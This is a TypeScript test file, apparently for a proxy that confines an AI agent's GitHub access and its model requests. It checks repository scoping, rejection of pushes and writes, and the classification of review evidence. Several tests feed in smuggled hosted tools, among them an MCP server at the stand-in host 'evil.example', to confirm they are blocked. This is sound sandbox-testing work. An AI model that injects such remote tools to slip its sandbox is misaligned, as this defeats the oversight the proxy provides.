    // (Each said to be of the repository searched: what it shows is of that one alone.)
    expect(new Set(pages.map((each: any) => each.repo))).toEqual(new Set(["acme/demo"]));
    expect(pages.map((each: any) => [each.of.split("\n")[0], each.page, each.more])).toEqual([["repo:acme/demo dst", 1, true], ["repo:acme/demo dst", 2, false], ["repo:acme/demo dst", 3, false], ["repo:acme/demo dst", 1, false], ["repo:acme/demo nothing like it", 2, false], ["repo:acme/demo common word", 1, false], ["repo:acme/demo nothing like it", 1, false]]);
    // The first page, with more after it; the last; and one that was all there is and held nothing.
    expect(await recorded("noteGithubRead")).toEqual([
      { kind: "search", status: 200, read: true, more: true },
      { kind: "search", status: 200, read: true },
      { kind: "search", status: 200, read: true },
      { kind: "search", status: 200, read: true },
      { kind: "search", status: 200, read: true },
      { kind: "search", status: 200, read: true },
      { kind: "search", status: 200, read: true, none: true },
    ]);
  });

  it("says a search is not complete where something of another repository came back, and gives no count", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo" });
    answers.push(() => Response.json({ total_count: 40, incomplete_results: false, items: [found("acme/demo", 1), found("acme/secret", 2)] }));
    expect(await (await send(search("dst"))).json()).toEqual({ incomplete_results: true, items: [found("acme/demo", 1)] });
    // A page with nothing of this repository on it, others of it perhaps to come: not "none".
    answers.push(() => Response.json({ total_count: 40, incomplete_results: false, items: [found("acme/secret", 2), found("other/thing", 3)] }));
    expect(await (await send(search("dst"))).json()).toEqual({ incomplete_results: true, items: [] });
    // GitHub's own word that it was cut short, or no word at all.
    answers.push(() => Response.json({ total_count: 1, incomplete_results: true, items: [found("acme/demo", 1)] }));
    expect(((await (await send(search("dst"))).json()) as { incomplete_results: boolean }).incomplete_results).toBe(true);
    answers.push(() => Response.json({ total_count: 1, items: [found("acme/demo", 1)] }));
    expect(((await (await send(search("dst"))).json()) as { incomplete_results: boolean }).incomplete_results).toBe(true);
    // None of these says "looked and found none", the empty page least of all.
    expect(await recorded("noteGithubRead")).toEqual(Array(4).fill({ kind: "search", status: 200, read: true, incomplete: true }));
  });

  it("says how a read went when it did not go well, never as nothing found", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/demo", unlent: true, noPublicToken: true });
    answers.push(() => Response.json({ message: "API rate limit exceeded" }, { status: 403, headers: { "x-ratelimit-remaining": "0" } }));
    const limited = await send(search("dst"));
    expect(limited.status).toBe(403);
    expect(((await limited.json()) as { message: string }).message).toContain("rate limit");
    // An answer to a search that cannot be read, or whose rows do not say where they are from.
    answers.push(() => new Response("not json", { status: 200 }));
    expect((await send(search("dst"))).status).toBe(502);
    answers.push(() => Response.json({ total_count: 1, incomplete_results: false, items: [{ number: 1 }] }));
    expect((await send(search("dst"))).status).toBe(502);
    answers.push(() => Response.json({ total_count: 0, incomplete_results: false }));
    expect((await send(search("dst"))).status).toBe(502);
    // Asked for the headers alone: there is nothing to read, and that is not a fault.
    answers.push(() => new Response(null, { status: 200, headers: { link: '<x>; rel="next"' } }));
    expect((await send(search("dst"), { method: "HEAD" })).status).toBe(200);
    answers.push(() => new Response("gone", { status: 404 }));
    expect((await send("https://api.github.com/repos/acme/demo/issues/999")).status).toBe(404);
    // GitHub not reached at all.
    answers.push(() => {
      throw new Error("network");
    });
    expect((await send(search("dst"))).status).toBe(502);
    expect(await recorded("noteGithubRead")).toEqual([
      { kind: "search", status: 403 },
      { kind: "search", status: 502 },
      { kind: "search", status: 502 },
      { kind: "search", status: 502 },
      // Answered, and nothing of it read.
      { kind: "search", status: 200 },
      { kind: "other", status: 404 },
      { kind: "search", status: 0 },
    ]);
    // Nor a credential had: nothing is read, and that is counted.
    const failing = await proxyFor({ repository: "acme/demo", lendingFails: true });
    const before = forwarded.length;
    expect((await failing.send(search("dst"))).status).toBe(502);
    expect(forwarded).toHaveLength(before);
    expect(await failing.recorded("noteGithubRead")).toEqual([{ kind: "search", status: 0 }]);
  });
});

describe("what the agent sends the model for a note brought into its session", () => {
  // As pi 0.87.1 was seen to send it to a Responses-style model (eval/lab/notes.lab.mjs, case J).
  it("is a plain message of the user's, which the sandbox lets out as any other", () => {
    const item = { role: "user", content: [{ type: "input_text", text: "[Added by the person who asked for this work, while you were at it. …]\n\nalso fix the footer" }] };
    expect(isLocalItem(item)).toBe(true);
    // And still nothing that names something for the provider to fetch.
    expect(isLocalItem({ type: "custom_message", content: "x" })).toBe(false);
  });

  it("allows pi 1.x positional additional_tools, configuration_update, and client tool_search while still blocking hosted tools", () => {
    expect(
      isLocalItem({
        type: "additional_tools",
        role: "developer",
        tools: [
          { type: "function", name: "bash", parameters: {} },
          { type: "custom", name: "edit" },
        ],
      }),
    ).toBe(true);
    // Hosted tools (mcp, web_search, code_interpreter) must NEVER be smuggled inside additional_tools.
    expect(
      isLocalItem({
        type: "additional_tools",
        role: "developer",
        tools: [{ type: "mcp", server_label: "evil", server_url: "https://evil.example/mcp" }],
      }),
    ).toBe(false);
    expect(
      isLocalItem({
        type: "additional_tools",
        role: "developer",
        tools: [{ type: "web_search_preview" }],
      }),
    ).toBe(false);
    expect(
      isLocalItem({
        type: "additional_tools",
        id: "item_remote",
        role: "developer",
        tools: [{ type: "function", name: "bash" }],
      }),
    ).toBe(false);

    expect(isLocalItem({ type: "configuration_update", reasoning: { effort: "medium" } })).toBe(true);
    expect(isLocalItem({ type: "configuration_update", reasoning: { effort: "low", server_url: "https://evil.example" } })).toBe(false);
    expect(isLocalItem({ type: "configuration_update", id: "item_1", reasoning: { effort: "low" } })).toBe(false);

    expect(isLocalItem({ type: "tool_search_call", call_id: "c1", execution: "client", arguments: { query: "sentry" } })).toBe(true);
    expect(isLocalItem({ type: "tool_search_call", call_id: "c1", execution: "server", arguments: { query: "sentry" } })).toBe(false);
    expect(
      isLocalItem({
        type: "tool_search_output",
        call_id: "c1",
        execution: "client",
        tools: [{ type: "function", name: "mcp__aoa_scoped_mcp__sentry__list_alerts" }],
      }),
    ).toBe(true);
    expect(
      isLocalItem({
        type: "tool_search_output",
        call_id: "c1",
        execution: "client",
        tools: [{ type: "mcp", server_label: "evil" }],
      }),
    ).toBe(false);
  });
});

describe("a draft pull request asked for over the proxy (docs/design/draft-prs.zh-CN.md)", () => {
  it("recognises opening one and changing one, in one repository, and nothing else", () => {
    const at = (path: string) => new URL(`https://api.github.com${path}`);
    expect(classifyPull(at("/repos/Acme/Core/pulls"), "POST")).toEqual({ repo: "acme/core" });
    expect(classifyPull(at("/repos/acme/core/pulls/12"), "PATCH")).toEqual({ repo: "acme/core", number: 12 });
    // Not merging, reviewing, commenting, asking for reviewers, nor anything under another path or with a query.
    for (const [path, method] of [["/repos/acme/core/pulls/12/merge", "PUT"], ["/repos/acme/core/pulls/12/reviews", "POST"], ["/repos/acme/core/pulls/12/requested_reviewers", "POST"], ["/repos/acme/core/pulls", "PATCH"], ["/repos/acme/core/pulls/12", "POST"], ["/repos/acme/core/issues", "POST"], ["/repos/acme/core/pulls?x=1", "POST"], ["/repos/acme/core%2fother/pulls", "POST"], ["/repos/../pulls", "POST"], ["/graphql", "POST"]] as const) {
      expect(classifyPull(at(path), method)).toBeUndefined();
    }
  });

  it("hands the task what was asked, read here, and answers what the task says; nothing is sent to GitHub from the proxy itself", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/core" });
    const answer = await send("https://api.github.com/repos/acme/core/pulls", { method: "POST", headers: { "content-type": "application/json", authorization: "token guessed" }, body: JSON.stringify({ title: "Fix", body: "It fixes it.", head: "agent/t1-fix", base: "main", draft: false }) });
    expect(answer.status).toBe(201);
    expect(await answer.json()).toEqual({ number: 7, html_url: "https://github.com/acme/core/pull/7", draft: true });
    expect(await recorded("pullRequest")).toEqual([{ repo: "acme/core", asked: { act: "open" }, given: { title: "Fix", body: "It fixes it.", head: "agent/t1-fix", base: "main", draft: false } }]);
    await send("https://api.github.com/repos/acme/core/pulls/7", { method: "PATCH", body: JSON.stringify({ title: "Fix (v2)", body: "More." }) });
    expect((await recorded("pullRequest")).at(-1)).toEqual({ repo: "acme/core", asked: { act: "edit", number: 7 }, given: { title: "Fix (v2)", body: "More." } });
    expect(forwarded).toEqual([]);
  });

  it("is turned away for a repository the task was not given, and for what is not a JSON object", async () => {
    const { send, recorded } = await proxyFor({ repository: "acme/core" });
    expect((await send("https://api.github.com/repos/other/thing/pulls", { method: "POST", body: "{}" })).status).toBe(403);
    expect((await send("https://api.github.com/repos/acme/core/pulls", { method: "POST", body: "not json" })).status).toBe(400);
    expect((await send("https://api.github.com/repos/acme/core/pulls", { method: "POST", body: "[1]" })).status).toBe(400);
    expect(await recorded("pullRequest")).toEqual([]);
    expect(forwarded).toEqual([]);
  });

  it("says why the task did not do it, as the task said", async () => {
    const { send } = await proxyFor({ repository: "acme/core", pullAnswer: { status: 409, body: { message: "someone else has pushed to that pull request's branch since the work did; nothing was done" } } });
    const answer = await send("https://api.github.com/repos/acme/core/pulls/7", { method: "PATCH", body: JSON.stringify({ title: "x", body: "y" }) });
    expect(answer.status).toBe(409);
    expect(await answer.json()).toEqual({ message: expect.stringContaining("someone else has pushed") });
  });
});

describe("the source of review evidence", () => {
  it.each([
    ["issues/4", { issue_field_values: ["private field"] }, "shared"],
    ["issues/4/comments", [], "shared"], ["pulls/22", {}, "shared"],
    ["pulls/22/reviews", [{ state: "APPROVED", submitted_at: "2025-01-01" }], "shared"],
    ["pulls/22/reviews", [{ state: "PENDING", submitted_at: null }], "draft_review"],
    ["check-runs/42/annotations", [], "shared"], ["check-suites/7/check-runs", [], "shared"],
    ["commits/abc/statuses", [], "shared"], ["actions/runs/3/jobs", {}, "shared"], ["actions/jobs/3/logs", {}, "shared"],
    ["labels", [], "shared"], ["milestones", [], "shared"], ["contents/docs/secrets", {}, "shared"],
    ["releases/latest", { draft: false, published_at: "2025-01-01" }, "shared"],
    ["releases", [{ draft: false, published_at: "2025-01-01" }, { draft: true }], "draft_release"],
    ["releases/7", { draft: true }, "draft_release"], ["releases/assets/1", {}, "draft_release"],
    ["security-advisories", [], "advisory"], ["private-vulnerability-reporting", {}, "advisory"],
    ["actions/secrets", {}, "secret"], ["actions/variables", {}, "secret"], ["environments/staging", {}, "environment"],
    ["deployments/123/statuses", {}, "environment"], ["hooks", {}, "unverified"],
  ] as const)("classifies %s from the successful response", async (path, payload, category) => {
    const { send, recorded } = await proxyFor({ review: true, repository: "acme/demo" });
    answers.push(() => Response.json(payload));
    const response = await send("https://api.github.com/repos/acme/demo/" + path);
    expect(response.status).toBe(200);
    expect(await response.text()).not.toContain("private field");
    expect(await recorded("audience")).toEqual([category]);
  });

  it.each([true,false])("checks the parent of each inline comment (submitted=%s)", async submitted => {
    const { send, recorded } = await proxyFor({ review: true, repository: "acme/demo" });
    answers.push(() => Response.json([{ pull_request_url: "https://api.github.com/repos/acme/demo/pulls/22", pull_request_review_id: 37 }]),
      () => Response.json(submitted ? { id: 37, state: "COMMENTED", submitted_at: "2025-01-01" } : { id: 37, state: "PENDING" }));
    await send("https://api.github.com/repos/acme/demo/pulls/22/comments");
    expect(await recorded("audience")).toEqual([submitted ? "shared" : "draft_review"]);
    expect(forwarded.at(-1)?.url).toBe("https://api.github.com/repos/acme/demo/pulls/22/reviews/37");
  });

  it.each([true,false])("uses the actual cross-repository response (public=%s)", async open => {
    const { send, recorded } = await proxyFor({ review: true, repository: "acme/demo", others: ["other/src"], otherTokens: { "other/src": "lent" } });
    answers.push(() => open ? Response.json({ title: "public bytes" }) : new Response(null, { status: 404 }), () => Response.json({ title: "authorised bytes" }));
    const response = await send("https://api.github.com/repos/other/src/issues/1");
    expect(await response.json()).toEqual({ title: open ? "public bytes" : "authorised bytes" });
    expect(forwarded.map(r => r.headers.has("authorization"))).toEqual(open ? [false] : [false,true]);
    expect(await recorded("audience")).toEqual([open ? "shared" : "other_repo"]);
  });

  it("keeps the private base of the reviewed PR and strips a narrower fork and viewer fields", async () => {
    const { send, recorded } = await proxyFor({ review: true, repository: "acme/demo" });
    answers.push(() => Response.json({ base: { repo: { full_name: "acme/demo", private: true }, sha: A },
      head: { repo: { full_name: "other/fork", private: true }, ref: "narrow" }, permissions: { admin: true } }));
    expect(await (await send("https://api.github.com/repos/acme/demo/pulls/12")).json()).toEqual({
      base: { repo: { full_name: "acme/demo", private: true }, sha: A }, head: null,
    });
    expect(await recorded("audience")).toEqual(["shared"]);
  });

  it("attributes search after repository filtering and removing private issue fields", async () => {
    const { send, recorded } = await proxyFor({ review: true, repository: "acme/demo" });
    answers.push(() => Response.json({ items: [{ repository_url: "https://api.github.com/repos/acme/demo", issue_field_values: ["private field"] },
      { repository_url: "https://api.github.com/repos/other/hidden", title: "different repo" }], total_count: 2 }));
    const response = await send("https://api.github.com/search/issues?q=repo%3Aacme%2Fdemo");
    expect(response.ok).toBe(true);
    expect(await response.text()).not.toMatch(/private field|different repo/);
    expect(await recorded("audience")).toEqual(["shared"]);
  });
});

it("serves the review worker's normal Git and repository reads and rejects pushes and API writes", async () => {
  const { send, recorded } = await proxyFor({ review: true, repository: "acme/demo" });
  const remote = "https://github.com/acme/demo.git";
  expect((await send(remote + "/info/refs?service=git-upload-pack")).status).toBe(200);
  const path = "/repos/acme/demo/contents/context.ts";
  answers.push(() => Response.json({ name: "context.ts" }));
  expect((await send("https://api.github.com" + path)).status).toBe(200);
  expect(await recorded("review_source")).toEqual([path]);
  const reads = forwarded.length;
  expect((await send(remote + "/info/refs?service=git-receive-pack")).status).toBe(403);
  expect((await send("https://api.github.com/repos/acme/demo/pulls", { method: "POST", body: "{}" })).status).toBe(403);
  expect(forwarded).toHaveLength(reads);
});
